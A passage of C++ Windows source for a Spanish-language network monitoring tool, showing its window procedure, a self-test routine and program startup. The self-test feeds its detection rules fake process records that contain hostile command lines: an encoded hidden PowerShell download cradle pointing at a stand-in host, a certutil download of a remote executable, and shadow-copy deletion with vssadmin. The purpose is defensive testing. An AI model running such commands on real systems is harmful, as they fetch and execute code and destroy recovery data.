            if (g_tab == T_ALERT && GetForegroundWindow() == h) g_seenAlerts = g_alerts.size();
            FillTab(g_tab);
            ShowDetail();
            UpdateTabTitles();
            InvalidateRect(g_hDash, nullptr, FALSE);
            UpdateStatus();
        }
        return 0;
    case WM_CTLCOLORSTATIC:
    case WM_CTLCOLOREDIT:
        if ((HWND)lp == g_hDetail) {
            SetTextColor((HDC)wp, K_TEXT);
            SetBkColor((HDC)wp, K_INPUT);
            return (LRESULT)g_kInput;
        }
        return DarkCtlColor(msg, wp, lp);
    case WM_CTLCOLORLISTBOX: case WM_CTLCOLORBTN:
        return DarkCtlColor(msg, wp, lp);
    case WM_NOTIFY: return OnNotify((NMHDR*)lp);
    case WM_COMMAND: OnCommand(LOWORD(wp), HIWORD(wp)); return 0;
    case WM_DESTROY:
        if (g_trayOk) Shell_NotifyIconW(NIM_DELETE, &g_nid);
        StopCap();
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(h, msg, wp, lp);
}

// ---------------------------------------------------------------------
//  Prueba sin ventana:  CentroRed.exe /selftest informe.txt segundos
// ---------------------------------------------------------------------
static void SelfTest(const std::wstring& rep, int secs) {
    std::wstring o;
    auto line = [&](const std::wstring& s) { o += s + L"\r\n"; };
    EngineInit();
    line(Fmt(L"elevado=%d  red=%d  ip=%s  router=%s  /%d  interfaz=%s", g_elevated ? 1 : 0, g_net.ok ? 1 : 0, Ip4(g_net.ip).c_str(), Ip4(g_net.gw).c_str(), g_net.prefix, g_net.ifName.c_str()));
    if (g_elevated) { StartCap(); line(Fmt(L"captura=%d sockets=%d err=%s", g_capOn ? 1 : 0, g_capSockets, g_capErr.c_str())); }
    // puerto nuevo de prueba (después de la línea base)
    SOCKET ls = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    sockaddr_in sa = {};
    sa.sin_family = AF_INET;
    sa.sin_port = htons(47123);
    bind(ls, (sockaddr*)&sa, sizeof(sa));
    listen(ls, 1);
    uint64_t t0 = GetTickCount64();
    while (GetTickCount64() - t0 < (uint64_t)secs * 1000) { EngineTick(); Sleep(500); }
    while (g_sweeping) { Sleep(200); }
    EngineTick();
    closesocket(ls);
    // procesos falsos para probar las reglas
    struct Fake { const wchar_t *name, *path, *cmd, *parent; } fakes[] = {
        { L"svchost.exe", L"C:\\Users\\Public\\svchost.exe", L"svchost.exe -k netsvcs", L"explorer.exe" },
        { L"powershell.exe", L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
          L"powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AeAAuAHQAZQBzAHQALwBhACcAKQA=", L"winword.exe" },
        { L"powershell.exe", L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", L"powershell -NoLogo -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgAGgAbwBsAGEAOwAgAEcAZQB0AC0ARABhAHQAZQA=", L"Terminal.exe" },
        { L"factura.pdf.exe", L"C:\\Users\\X\\Downloads\\factura.pdf.exe", L"factura.pdf.exe", L"explorer.exe" },
        { L"certutil.exe", L"C:\\Windows\\System32\\certutil.exe", L"certutil -urlcache -split -f http://x.test/a.exe a.exe", L"cmd.exe" },
        { L"vssadmin.exe", L"C:\\Windows\\System32\\vssadmin.exe", L"vssadmin delete shadows /all /quiet", L"cmd.exe" },
        { L"scvhost.exe", L"C:\\ProgramData\\scvhost.exe", L"scvhost.exe", L"services.exe" },
        { L"notepad.exe", L"C:\\Windows\\System32\\notepad.exe", L"notepad.exe C:\\a.txt", L"explorer.exe" },
    };
    line(L"--- reglas de procesos (simulados)");
    DWORD fpid = 900001;
    for (auto& f : fakes) {
        ProcInfo p;
        p.pid = fpid++;
        p.name = f.name; p.path = f.path; p.cmd = f.cmd; p.parent = f.parent;
        Analyze(p);
        line(Fmt(L"  %-18s puntaje=%d  firma=%d  ", f.name, p.score, p.sig) + p.reasons);
    }
    // escaneo simulado desde un equipo de la LAN
    if (g_net.ok) {
        DWORD fake = (g_net.ip & g_net.mask) | 0xFE;
        if (fake == g_net.ip) fake ^= 1;
        for (int i = 0; i < 20; ++i) {
            Packet pk;
            pk.ipver = 4; pk.proto = 6; pk.dir = DIR_IN; pk.tcpFlags = TF_SYN; pk.ft = NowFt();
            uint8_t a[4] = { (uint8_t)(fake >> 24), (uint8_t)(fake >> 16), (uint8_t)(fake >> 8), (uint8_t)fake };
            memcpy(pk.src, a, 4);
            memcpy(pk.dst, &sa.sin_addr, 4);
            uint32_t me = htonl(g_net.ip);
            memcpy(pk.dst, &me, 4);
            pk.sport = 50000; pk.dport = (uint16_t)(20 + i * 7);
            pk.data.resize(40);
            ProcessPacket(pk);
        }
        line(L"escaneo simulado desde " + Ip4(fake));
    }
    line(Fmt(L"--- dispositivos (%d)", (int)g_devs.size()));
    for (auto& kv : g_devs) { auto& d = kv.second; line(Fmt(L"  %-16s %-18s %-24s %-22s online=%d nuevo=%d", Ip4(d.ip).c_str(), d.hasMac ? MacText(d.mac).c_str() : L"", d.vendor.c_str(), d.name.c_str(), d.online, d.isNew)); }
    line(Fmt(L"--- puertos (%d)", (int)g_listens.size()));
    for (auto& kv : g_listens) { auto& l = kv.second; line(Fmt(L"  %s %5u %-20s expuesto=%d nuevo=%d %s", l.proto == 6 ? L"TCP" : L"UDP", l.port, l.addr.c_str(), l.exposed, l.isNew, l.proc.c_str())); }
    int analyzed = 0, unsigned_ = 0;
    for (auto& kv : g_procs) { if (kv.second.analyzed) ++analyzed; if (kv.second.sig == 0) ++unsigned_; }
    line(Fmt(L"--- procesos=%d analizados=%d sin_firma=%d", (int)g_procs.size(), analyzed, unsigned_));
    for (auto& kv : g_procs) if (kv.second.score >= 2) line(Fmt(L"  %-26s pid=%-6lu puntaje=%d  ", kv.second.name.c_str(), kv.first, kv.second.score) + kv.second.reasons + L"  [" + kv.second.path + L"]");
    std::vector<const Peer*> ps;
    for (auto& kv : g_peers) ps.push_back(&kv.second);
    std::sort(ps.begin(), ps.end(), [](const Peer* a, const Peer* b) { return a->bIn + a->bOut + a->activeConns > b->bIn + b->bOut + b->activeConns; });
    line(Fmt(L"--- quien me habla (%d)", (int)ps.size()));
    for (size_t i = 0; i < ps.size() && i < 25; ++i)
        line(Fmt(L"  %-40s %-30s in=%-10llu out=%-10llu con=%u lan=%d  ", ps[i]->ip.c_str(), ps[i]->name.c_str(), (unsigned long long)ps[i]->bIn, (unsigned long long)ps[i]->bOut,
                 ps[i]->activeConns, ps[i]->lan) + JoinSet(ps[i]->procs));
    line(Fmt(L"--- conexiones=%d   trafico total in=%s/s out=%s/s", (int)g_conns.size(), FormatBytes(g_rIn).c_str(), FormatBytes(g_rOut).c_str()));
    line(Fmt(L"--- alertas (%d)", (int)g_alerts.size()));
    for (auto& a : g_alerts) line(L"  [" + std::wstring(kSevName[a.sev]) + L"] " + a.cat + L" | " + a.title + Fmt(L" (x%d)", a.count));
    StopCap();
    WriteFileUtf8(rep, L"\xFEFF" + o);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, PWSTR, int nCmdShow) {
    g_hInst = hInst;
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    INITCOMMONCONTROLSEX icc = { sizeof(icc), ICC_LISTVIEW_CLASSES | ICC_BAR_CLASSES | ICC_STANDARD_CLASSES | ICC_TAB_CLASSES };
    InitCommonControlsEx(&icc);
    HDC sdc = GetDC(nullptr);
    g_scale = GetDeviceCaps(sdc, LOGPIXELSX) / 96.0;
    ReleaseDC(nullptr, sdc);
    g_elevated = IsElevated();
    SetPriorityClass(GetCurrentProcess(), BELOW_NORMAL_PRIORITY_CLASS);

    NONCLIENTMETRICSW ncm = {};
    ncm.cbSize = sizeof(ncm);
    SystemParametersInfoW(SPI_GETNONCLIENTMETRICS, sizeof(ncm), &ncm, 0);
    g_hFont = CreateFontIndirectW(&ncm.lfMessageFont);
    LOGFONTW lf = ncm.lfMessageFont;
    lf.lfWeight = FW_BOLD;
    g_hFontBold = CreateFontIndirectW(&lf);
    lf.lfHeight = -S(26);
    g_hFontBig = CreateFontIndirectW(&lf);
    lf = ncm.lfMessageFont;
    lf.lfHeight = (LONG)(lf.lfHeight * 0.92);
    g_hFontSmall = CreateFontIndirectW(&lf);
    g_hFontMono = CreateFontW(-S(13), 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, 0, 0, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");

    {
        int argc = 0;
        LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);
        if (argv && argc >= 4 && EqualsI(argv[1], L"/selftest")) {
            SelfTest(argv[2], std::max(3, _wtoi(argv[3])));
            TerminateProcess(GetCurrentProcess(), 0);
        }
        for (int i = 1; argv && i < argc; ++i) if (EqualsI(argv[i], L"/tray")) g_startTray = true;
        if (argv) LocalFree(argv);
    }
    // una sola instancia: si ya está abierto, mostrarlo
    HANDLE mx = CreateMutexW(nullptr, TRUE, L"CentroRed_tio_sistemas");
    if (mx && GetLastError() == ERROR_ALREADY_EXISTS) {
        HWND other = FindWindowW(L"CentroRedMain", nullptr);
        if (other) { ShowWindow(other, SW_SHOW); ShowWindow(other, SW_RESTORE); SetForegroundWindow(other); return 0; }
    }

    LoadConfig();
    DarkInit();
    LoadWallpaper();

    WNDCLASSEXW wc = {};
    wc.cbSize = sizeof(wc);
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wc.hbrBackground = CreateSolidBrush(K_BG);
    wc.lpszClassName = L"CentroRedMain";
    wc.hIcon = (HICON)LoadImageW(hInst, MAKEINTRESOURCEW(1), IMAGE_ICON, GetSystemMetrics(SM_CXICON), GetSystemMetrics(SM_CYICON), 0);
    wc.hIconSm = (HICON)LoadImageW(hInst, MAKEINTRESOURCEW(1), IMAGE_ICON, GetSystemMetrics(SM_CXSMICON), GetSystemMetrics(SM_CYSMICON), 0);
    RegisterClassExW(&wc);
    WNDCLASSEXW dc = {};
    dc.cbSize = sizeof(dc);
    dc.hInstance = hInst;
    dc.hCursor = LoadCursor(nullptr, IDC_HAND);
    dc.lpfnWndProc = DashProc;
    dc.lpszClassName = L"CentroRedDash";
    RegisterClassExW(&dc);

    std::wstring title = L"CentroRed \u2014 centro de monitoreo de red";
    if (g_elevated) title += L"  [Administrador]";
    title += std::wstring(L"   \u00B7   ") + kCredit;
    RECT wa;
    SystemParametersInfoW(SPI_GETWORKAREA, 0, &wa, 0);
    int w = std::min(S(1400), (int)(wa.right - wa.left)), ht = std::min(S(900), (int)(wa.bottom - wa.top));
    HWND hwnd = CreateWindowExW(0, wc.lpszClassName, title.c_str(), WS_OVERLAPPEDWINDOW | WS_CLIPCHILDREN, wa.left + ((wa.right - wa.left) - w) / 2,
                                wa.top + ((wa.bottom - wa.top) - ht) / 2, w, ht, nullptr, nullptr, hInst, nullptr);
    if (!hwnd) return 1;
    DarkApply(hwnd);
    EngineInit();
    if (g_elevated) StartCap();
    SetCapButton();
    ShowTab(T_ALERT);
    if (!g_startTray) { ShowWindow(hwnd, nCmdShow); UpdateWindow(hwnd); }
    if (!g_elevated) g_msg = L"Sin admin: vigila procesos, puertos, conexiones y dispositivos. Para bytes por IP y escaneos, activa la captura.";
    UpdateStatus();
    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        if (PreTranslate(msg)) continue;
        if (!IsDialogMessageW(hwnd, &msg)) {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
    }
    TerminateProcess(GetCurrentProcess(), (UINT)msg.wParam);
    return 0;
}
